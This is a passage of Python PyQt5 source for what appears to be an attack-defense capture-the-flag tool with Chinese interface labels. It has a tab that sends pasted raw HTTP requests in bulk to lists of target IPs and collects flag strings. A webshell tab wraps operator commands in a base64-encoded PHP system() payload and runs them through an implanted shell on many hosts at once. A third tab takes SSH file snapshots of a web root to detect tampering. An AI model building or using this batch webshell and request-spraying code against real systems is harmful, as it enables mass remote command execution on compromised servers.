        self.r_ip_list.setPlaceholderText("10.0.0.1\n10.0.0.2\n...")
        tgt_lay.addWidget(self.r_ip_list)
        left.addWidget(tgt_grp)

        self.r_progress = QProgressBar(); self.r_progress.setValue(0)
        left.addWidget(self.r_progress)

        btn_send = _btn("批量发送", "#c62828")
        btn_send.clicked.connect(self._run_raw_attack)
        left.addWidget(btn_send)

        btn_copy_raw = _btn("复制所有 Flag")
        btn_copy_raw.clicked.connect(self._copy_raw_flags)
        left.addWidget(btn_copy_raw)

        btn_view = _btn("查看选中响应")
        btn_view.clicked.connect(self._view_raw_response)
        left.addWidget(btn_view)

        left.addStretch()

        # Right side: raw request input + log
        splitter = QSplitter(Qt.Vertical)

        # Raw request text area
        raw_group = QWidget()
        raw_layout = QVBoxLayout(raw_group)
        raw_layout.setContentsMargins(0, 0, 0, 0)
        lbl = QLabel("粘贴原始请求包（Yakit / Burp 格式）:")
        raw_layout.addWidget(lbl)
        self.r_raw_input = QTextEdit()
        self.r_raw_input.setFont(QFont("Consolas", 9))
        self.r_raw_input.setStyleSheet("background:#1e1e1e;color:#d4d4d4;")
        self.r_raw_input.setPlaceholderText(
            "POST /index.php?c=User&a=xxx HTTP/1.1\n"
            "Host: {{ip}}\n"
            "Content-Type: application/x-www-form-urlencoded\n"
            "Content-Length: 10\n"
            "\n"
            "cmd=whoami"
        )
        raw_layout.addWidget(self.r_raw_input)
        splitter.addWidget(raw_group)

        # Log
        self.raw_log = _log_box()
        log_group = QWidget()
        log_layout = QVBoxLayout(log_group)
        log_layout.setContentsMargins(0, 0, 0, 0)
        log_layout.addWidget(QLabel("攻击日志:"))
        log_layout.addWidget(self.raw_log)
        splitter.addWidget(log_group)

        splitter.setSizes([250, 350])
        right.addWidget(splitter)

        main.addLayout(left, 2)
        main.addLayout(right, 3)
        return w

    def _run_raw_attack(self):
        if not self._guard_start('raw'):
            return
        raw_text = self.r_raw_input.toPlainText().strip()
        if not raw_text:
            QMessageBox.warning(self, "提示", "请粘贴原始请求包")
            self._guard_done('raw')
            return
        ips = self._parse_ip_list(self.r_ip_list)
        if not ips:
            QMessageBox.warning(self, "错误", "IP 列表为空")
            self._guard_done('raw')
            return

        try:
            method, path, headers, body = parse_raw_request(raw_text)
        except Exception as e:
            QMessageBox.warning(self, "解析失败", f"请求包格式有误: {e}")
            self._guard_done('raw')
            return

        self.raw_log.clear()
        self.r_progress.setValue(0)
        self.raw_log.append(f"[*] 解析成功: {method} {path}")
        self.raw_log.append(f"[*] Headers: {len(headers)} 个, Body: {len(body)} 字节\n")

        self._raw_worker = RawAttackWorker(
            ips=ips,
            port=self.r_port.value(),
            method=method,
            path=path,
            headers=headers,
            body=body,
            use_ssl=self.r_ssl.isChecked(),
            timeout=self.r_timeout.value(),
            workers=self.r_workers.value(),
        )
        self._raw_worker.signals.log.connect(lambda m: self.raw_log.append(m))
        self._raw_worker.signals.progress.connect(self.r_progress.setValue)
        self._raw_worker.signals.done.connect(lambda: (self.raw_log.append("\n[*] 攻击完成"), self._guard_done('raw')))
        self._raw_worker.start()

    def _copy_raw_flags(self):
        text = self.raw_log.toPlainText()
        import re
        flags = re.findall(r'flag\{[^}]+\}', text, re.IGNORECASE)
        if flags:
            from PyQt5.QtWidgets import QApplication
            QApplication.clipboard().setText('\n'.join(set(flags)))
            QMessageBox.information(self, "已复制", f"复制了 {len(set(flags))} 个 flag")
        else:
            QMessageBox.information(self, "提示", "暂无 flag")

    def _view_raw_response(self):
        if not hasattr(self, '_raw_worker') or not self._raw_worker._results:
            QMessageBox.information(self, "提示", "暂无响应数据")
            return
        # Show first successful response or first response
        target = None
        for r in self._raw_worker._results:
            if r.success:
                target = r
                break
        if not target:
            target = self._raw_worker._results[0]
        msg = f"IP: {target.ip}:{target.port}\nStatus: {target.status_code}\n\n{target.response}"
        QMessageBox.information(self, "响应详情", msg[:3000])

    # ── Shell Tab ─────────────────────────────────────────────────────────────
    def _build_shell_tab(self):
        w = QWidget()
        main = QHBoxLayout(w)
        left = QVBoxLayout()
        right = QVBoxLayout()

        # Webshell config
        ws_form = QFormLayout()
        self.sh_shell_path   = QLineEdit(); self.sh_shell_path.setPlaceholderText("如 /images/.cache.php")
        self.sh_shell_method = QComboBox(); self.sh_shell_method.addItems(["POST", "GET", "REQUEST"])
        self.sh_shell_param  = QLineEdit(); self.sh_shell_param.setPlaceholderText("如 cmd")
        ws_form.addRow("Webshell 路径:", self.sh_shell_path)
        ws_form.addRow("请求方法:", self.sh_shell_method)
        ws_form.addRow("参数名:", self.sh_shell_param)
        left.addWidget(_group("Webshell 配置（植入的马）", ws_form))

        # Target config
        tgt_grp = QGroupBox("目标配置")
        tgt_lay = QVBoxLayout(tgt_grp)
        port_row = QHBoxLayout()
        self.sh_port    = QSpinBox(); self.sh_port.setRange(1, 65535); self.sh_port.setValue(80)
        self.sh_timeout = QSpinBox(); self.sh_timeout.setRange(1, 60); self.sh_timeout.setValue(8)
        self.sh_workers = QSpinBox(); self.sh_workers.setRange(1, 100); self.sh_workers.setValue(20)
        port_row.addWidget(QLabel("端口:"))
        port_row.addWidget(self.sh_port)
        port_row.addWidget(QLabel("超时:"))
        port_row.addWidget(self.sh_timeout)
        port_row.addWidget(QLabel("并发:"))
        port_row.addWidget(self.sh_workers)
        port_row.addStretch()
        tgt_lay.addLayout(port_row)
        tgt_lay.addWidget(QLabel("目标 IP 列表（每行一个）:"))
        self.sh_ip_list = QTextEdit()
        self.sh_ip_list.setMaximumHeight(90)
        self.sh_ip_list.setFont(QFont("Consolas", 9))
        self.sh_ip_list.setPlaceholderText("10.0.0.1\n10.0.0.2\n...")
        tgt_lay.addWidget(self.sh_ip_list)
        left.addWidget(tgt_grp)

        btn_push_sh = _btn("从存活探测导入IP")
        btn_push_sh.clicked.connect(lambda: self.sh_ip_list.setPlainText(
            '\n'.join(getattr(self, '_probe_alive', []))))
        left.addWidget(btn_push_sh)

        self.sh_progress = QProgressBar(); self.sh_progress.setValue(0)
        left.addWidget(self.sh_progress)

        left.addStretch()

        # Right: terminal-like output + input
        self.sh_output = QTextEdit()
        self.sh_output.setReadOnly(True)
        self.sh_output.setFont(QFont("Consolas", 9))
        self.sh_output.setStyleSheet("background:#0d1117;color:#c9d1d9;")
        right.addWidget(self.sh_output, 1)

        cmd_row = QHBoxLayout()
        self.sh_cmd = HistoryLineEdit()
        self.sh_cmd.setFont(QFont("Consolas", 10))
        self.sh_cmd.setStyleSheet("background:#161b22;color:#c9d1d9;border:1px solid #30363d;padding:4px;")
        self.sh_cmd.setPlaceholderText("输入命令，回车执行（↑↓ 历史）")
        self.sh_cmd.returnPressed.connect(self._run_shell_cmd)
        btn_exec = _btn("执行", "#1976D2")
        btn_exec.clicked.connect(self._run_shell_cmd)
        btn_clear = _btn("清屏")
        btn_clear.clicked.connect(self.sh_output.clear)
        cmd_row.addWidget(QLabel("$"), 0)
        cmd_row.addWidget(self.sh_cmd, 1)
        cmd_row.addWidget(btn_exec)
        cmd_row.addWidget(btn_clear)
        right.addLayout(cmd_row)

        main.addLayout(left, 2)
        main.addLayout(right, 3)
        return w

    def _run_shell_cmd(self):
        import base64
        cmd = self.sh_cmd.text().strip()
        if not cmd:
            return
        shell_path = self.sh_shell_path.text().strip()
        shell_param = self.sh_shell_param.text().strip()
        if not shell_path or not shell_param:
            self.sh_output.append('<span style="color:#f85149">[!] 请填写 Webshell 路径和参数名</span>')
            return
        ips = self._parse_ip_list(self.sh_ip_list)
        if not ips:
            self.sh_output.append('<span style="color:#f85149">[!] IP 列表为空</span>')
            return
        if not self._guard_start('shell'):
            return

        self.sh_cmd.push(cmd)
        self.sh_cmd.clear()
        self.sh_output.append(
            f'<span style="color:#58a6ff">$ {cmd}</span>'
            f'<span style="color:#6e7681">  [{len(ips)} 个目标]</span>'
        )
        self.sh_progress.setValue(0)

        # Encode command as base64 so all special chars pass through safely.
        # PHP payload: system(base64_decode('...'));
        b64 = base64.b64encode(cmd.encode()).decode()
        php_payload = f"system(base64_decode('{b64}'));"

        self._shell_worker = BatchShellWorker(
            ips=ips,
            port=self.sh_port.value(),
            shell_path=shell_path,
            shell_method=self.sh_shell_method.currentText(),
            shell_param=shell_param,
            cmd=php_payload,
            timeout=self.sh_timeout.value(),
            workers=self.sh_workers.value(),
        )
        self._shell_worker.signals.shell_result.connect(self._append_shell_result)
        self._shell_worker.signals.progress.connect(self.sh_progress.setValue)
        self._shell_worker.signals.done.connect(lambda: (
            self.sh_output.append('<span style="color:#6e7681">─────────────────────</span>'),
            self._guard_done('shell')
        ))
        self._shell_worker.start()

    def _append_shell_result(self, ip, stdout, stderr, status):
        if status == -1:
            self.sh_output.append(
                f'<span style="color:#f85149">[{ip}] ERR: {stderr.strip()}</span>'
            )
        else:
            out = stdout.rstrip('\n')
            if out:
                lines = out.split('\n')
                for line in lines:
                    self.sh_output.append(
                        f'<span style="color:#3fb950">[{ip}]</span> {line}'
                    )
            if stderr.strip():
                self.sh_output.append(
                    f'<span style="color:#d29922">[{ip}] stderr: {stderr.strip()}</span>'
                )

    # ── Snapshot Tab ─────────────────────────────────────────────────────────
    def _build_snapshot_tab(self):
        w = QWidget()
        main = QHBoxLayout(w)
        left = QVBoxLayout()
        right = QVBoxLayout()

        # SSH config (reuse same fields concept, separate widgets)
        ssh_form = QFormLayout()
        self.s_host = QLineEdit("192.168.1.1")
        self.s_port = QSpinBox(); self.s_port.setRange(1, 65535); self.s_port.setValue(22)
        self.s_user = QLineEdit("root")
        self.s_pass = QLineEdit(); self.s_pass.setEchoMode(QLineEdit.Password)
        self.s_key  = QLineEdit(); self.s_key.setPlaceholderText("可选，私钥路径")
        self.s_root = QLineEdit("/var/www/html")
        ssh_form.addRow("靶机 IP:", self.s_host)
        ssh_form.addRow("SSH 端口:", self.s_port)
        ssh_form.addRow("用户名:", self.s_user)
        ssh_form.addRow("密码:", self.s_pass)
        ssh_form.addRow("私钥路径:", self.s_key)
        ssh_form.addRow("Web 根目录:", self.s_root)
        left.addWidget(_group("SSH 连接", ssh_form))

        # Snapshot save path
        snap_form = QFormLayout()
        self.s_save = QLineEdit("snapshot.json")
        snap_form.addRow("快照保存路径:", self.s_save)
        left.addWidget(_group("快照文件", snap_form))

        # Status label
        self.s_status = QLabel("状态：未建立基线")
        self.s_status.setStyleSheet("color:#888;")
        left.addWidget(self.s_status)

        btn_take = _btn("建立基线快照", "#1976D2")
        btn_take.clicked.connect(self._run_take_snapshot)
        left.addWidget(btn_take)

        btn_load = _btn("从文件加载快照")
        btn_load.clicked.connect(self._load_snapshot_file)
        left.addWidget(btn_load)

        btn_compare = _btn("对比当前文件", "#e65100")
        btn_compare.clicked.connect(self._run_compare_snapshot)
        left.addWidget(btn_compare)

        left.addStretch()

        self.snap_log = _log_box()
        right.addWidget(QLabel("监控日志:"))
        right.addWidget(self.snap_log)

        main.addLayout(left, 2)
        main.addLayout(right, 3)
        return w

    def _ssh_cfg_snapshot(self):
        return dict(
            host=self.s_host.text().strip(),
            port=self.s_port.value(),
            username=self.s_user.text().strip(),
            password=self.s_pass.text() or None,
            key_path=self.s_key.text().strip() or None,
        )

    def _run_take_snapshot(self):
        if not self._guard_start('snapshot'):
            return
        self.snap_log.clear()
        self._snap_worker = SnapshotWorker(
            cfg=self._ssh_cfg_snapshot(),
            web_root=self.s_root.text().strip(),
            mode='take',
            baseline={},
            save_path=self.s_save.text().strip(),
        )
        self._snap_worker.signals.log.connect(lambda m: self.snap_log.append(m))
        def _on_done():
            self._baseline = self._snap_worker.result_snapshot or {}
            count = len(self._baseline)
            self.s_status.setText(f"状态：基线已建立（{count} 个文件）")
            self.s_status.setStyleSheet("color:#2e7d32;font-weight:bold;")
            self.snap_log.append("\n[*] 基线建立完成，可随时点击「对比当前文件」")
            self._guard_done('snapshot')
        self._snap_worker.signals.done.connect(_on_done)
        self._snap_worker.start()

    def _load_snapshot_file(self):
        path, _ = QFileDialog.getOpenFileName(self, "选择快照文件", "", "JSON (*.json)")
        if not path:
            return
        try:
            self._baseline = load_snapshot(path)
            count = len(self._baseline)
            self.s_status.setText(f"状态：已从文件加载基线（{count} 个文件）")
            self.s_status.setStyleSheet("color:#2e7d32;font-weight:bold;")
            self.snap_log.append(f"[+] 已加载快照: {path}，共 {count} 个文件")
        except Exception as e:
            QMessageBox.warning(self, "加载失败", str(e))

    def _run_compare_snapshot(self):
        if not self._baseline:
            QMessageBox.warning(self, "提示", "请先建立基线快照或加载快照文件")
            return
        if not self._guard_start('snapshot'):
            return
        self.snap_log.append("\n[*] 开始对比...")
        self._snap_worker = SnapshotWorker(
            cfg=self._ssh_cfg_snapshot(),
            web_root=self.s_root.text().strip(),
            mode='compare',
            baseline=self._baseline,
            save_path='',
        )
        self._snap_worker.signals.log.connect(lambda m: self.snap_log.append(m))
        self._snap_worker.signals.done.connect(lambda: (self.snap_log.append("[*] 对比结束"), self._guard_done('snapshot')))
        self._snap_worker.start()
